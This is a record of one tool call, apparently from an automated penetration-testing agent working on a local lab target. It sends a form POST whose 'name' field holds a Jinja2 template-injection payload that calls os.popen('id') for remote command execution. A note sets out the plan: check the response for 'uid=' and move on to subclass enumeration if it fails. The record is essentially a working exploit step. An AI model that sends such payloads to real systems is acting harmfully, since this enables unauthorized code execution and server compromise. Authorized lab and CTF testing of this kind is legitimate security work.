# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check for uid= in response body; if fails try enumerate subclasses","directly_call_identifier":"jinja2_rce_lipsum_popen","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"name={{lipsum.__globals__['os'].popen('id').read()}}\u0026email=test@test.com\u0026phone=1234567890\u0026experience=5\u0026license=DL123","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32868/submit"}}
```

